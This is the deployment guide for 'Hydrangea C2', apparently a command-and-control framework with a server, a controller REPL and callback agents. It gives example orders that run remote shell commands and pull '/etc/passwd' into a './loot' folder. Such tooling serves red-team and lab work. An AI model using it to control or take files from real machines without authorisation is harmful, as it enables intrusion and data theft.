# Hydrangea C2 — Installation & Deployment

## Prerequisites

| Component | Requirement |
|---|---|
| Server & Controller | Python **3.10+**, [Poetry](https://python-poetry.org/) |
| Go agent (manual build) | Go **1.23+** |
| Go agent (cross-compile) | [Nix](https://nixos.org/) |
| TLS auto-cert | `openssl` in `PATH` |

### Install Python dependencies

Run once from the project root after cloning:

```bash
poetry install
```

This creates an isolated virtualenv and installs `rich`, `prompt_toolkit`, and the dev linter `ruff`.

---

## 1) Server and Controller on Different Machines

### 1.1 Start the server on Host A

```bash
# Plain TCP, single port
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 \
  --storage ./server_storage \
  --auth-token supersecret

# Multiple ports
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 9001 \
  --storage ./server_storage \
  --auth-token supersecret

# With TLS — auto-generates a self-signed cert via openssl
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 \
  --auth-token supersecret --tls-auto

# With TLS — bring your own cert/key
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 \
  --auth-token supersecret --tls-cert server.crt --tls-key server.key
```

When TLS is enabled the server prints a SHA-256 fingerprint at startup — copy it for use with the controller and agents.

**Notes**
- `--host 0.0.0.0` binds to all interfaces so both controller and clients can reach it.
- Files pulled from clients land under `server_storage/<client_id>/` unless you pass an absolute `--dest`.
- Both controller and client connections are accepted on the same port(s).

### 1.2 Start the controller on Host B

```bash
# Plain TCP
poetry run hydrangea-ctl --host <SERVER_IP> --port 9000 --auth-token supersecret

# With TLS + fingerprint pinning (fingerprint from the server startup banner)
poetry run hydrangea-ctl --host <SERVER_IP> --port 9000 --auth-token supersecret \
  --tls --tls-fingerprint <hex>

# UI flags
poetry run hydrangea-ctl --host <SERVER_IP> --port 9000 --auth-token supersecret \
  --no-banner --no-color
```

The controller validates connectivity and the auth token before entering the REPL.

Once inside, list connected clients and send orders:

```
>> clients
>> use laptop1
>> list --path /var/log
>> exec --command "uname -a" --shell
>> session
```

> Replace `<SERVER_IP>` with Host A's reachable IP or DNS name (e.g. `10.0.0.5`).

### 1.3 Connect a client to the server

```bash
# Plain TCP
./hydrangea-client --server <SERVER_IP> --port 9000 \
  --auth-token supersecret --client-id laptop1

# With TLS + fingerprint pinning
./hydrangea-client --server <SERVER_IP> --port 9000 \
  --auth-token supersecret --client-id laptop1 \
  --tls --tls-fingerprint <hex>
```

Once connected, `clients` in the REPL will show `laptop1` and you can target it.

**Firewall checklist**
- Allow inbound TCP on the server port(s) (e.g. 9000) on Host A.
- Both Host B (controller) and client machines must be able to reach `<SERVER_IP>:9000`.

---

## 2) Server and Controller on the Same Machine

Convenient for local labs or a single jump box.

### 2.1 Start the server

```bash
poetry run hydrangea-server --host 127.0.0.1 --ports 9000 \
  --storage ./server_storage \
  --auth-token supersecret
```

Use `--host 0.0.0.0` instead if remote clients also need to reach this server.

### 2.2 Start the controller

```bash
# Connect and open the REPL
poetry run hydrangea-ctl --port 9000 --auth-token supersecret

# Or let the controller auto-start a server instance for you
poetry run hydrangea-ctl --port 9000 --auth-token supersecret --start-srv
```

`--start-srv` spawns `hydrangea-server` in the background with the same host/port/token, then immediately opens the REPL — useful for single-machine labs.

### 2.3 Connect a client

```bash
# Same-box client
./hydrangea-client --server 127.0.0.1 --port 9000 \
  --auth-token supersecret --client-id labvm

# Remote client pointing at this box
./hydrangea-client --server <THIS_BOX_IP> --port 9000 \
  --auth-token supersecret --client-id remote1
```

---

## 3) Quick Full Example (same machine, plain TCP)

```bash
# Terminal 1 — server
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 \
  --storage ./loot --auth-token s3cr3t

# Terminal 2 — controller
poetry run hydrangea-ctl --port 9000 --auth-token s3cr3t

# Terminal 3 — agent (after building it)
./hydrangea-client --server 127.0.0.1 --port 9000 \
  --auth-token s3cr3t --client-id testbox
```

Then in the REPL:

```
>> clients
  testbox

>> use testbox
>> session
>> list --path /tmp
>> exec --command "id" --shell
>> pull --src /etc/passwd --dest passwd.txt
```

---

## 4) Full Example with TLS

```bash
# Terminal 1 — server (generates hydrangea.crt / hydrangea.key on first run)
poetry run hydrangea-server --host 0.0.0.0 --ports 9000 \
  --auth-token s3cr3t --tls-auto
# Server prints:  Fingerprint  a1b2c3d4...

# Terminal 2 — controller (pin the fingerprint)
poetry run hydrangea-ctl --port 9000 --auth-token s3cr3t \
  --tls --tls-fingerprint a1b2c3d4...

# Build a TLS-pinned agent from the REPL
>> build-client --server-host 10.0.0.5 --server-port 9000 \
     --build-auth-token s3cr3t \
     --build-tls --build-tls-fingerprint a1b2c3d4...
```

The generated agent connects over TLS and rejects any certificate that doesn't match the pinned fingerprint.

---

## 5) Running the Server as a systemd Service

Create `/etc/systemd/system/hydrangea-server.service`, replacing paths and token:

```ini
[Unit]
Description=Hydrangea C2 Server
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
WorkingDirectory=/opt/hydrangea
ExecStart=/opt/hydrangea/.venv/bin/hydrangea-server \
  --host 0.0.0.0 --ports 9000 \
  --storage /opt/hydrangea/server_storage \
  --auth-token supersecret
Restart=on-failure
RestartSec=2s
User=hydrangea
Group=hydrangea
NoNewPrivileges=true

[Install]
WantedBy=multi-user.target
```

> The Poetry virtualenv binary is at `.venv/bin/hydrangea-server` when `poetry install` is run with `POETRY_VIRTUALENVS_IN_PROJECT=true`, or find the path with `poetry run which hydrangea-server`.

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now hydrangea-server
journalctl -u hydrangea-server -f
```

---

## Troubleshooting

* **`unknown_target` from the controller** — the client ID isn't connected (or there's a typo). Run `clients` to see the exact registered ID.
* **`list` returns no output** — by default `list` waits and renders; if the client is slow, pass `--timeout 30` to extend the wait.
* **`exec` timeout** — the default is 30 s; pass `--timeout <sec>` for long-running commands.
* **Pulled file not where expected** — relative `--dest` stores under `server_storage/<client_id>/`; use an absolute path to force an exact server-side location.
* **Clients can't connect** — verify `--host 0.0.0.0` on the server, firewall rules on the server port, and that the auth token matches exactly on all three components.
* **TLS fingerprint mismatch** — copy the fingerprint directly from the server startup banner; both `aabbcc…` and `AA:BB:CC:…` formats are accepted.
* **`openssl` not found** — install `openssl` or provide `--tls-cert`/`--tls-key` instead of `--tls-auto`.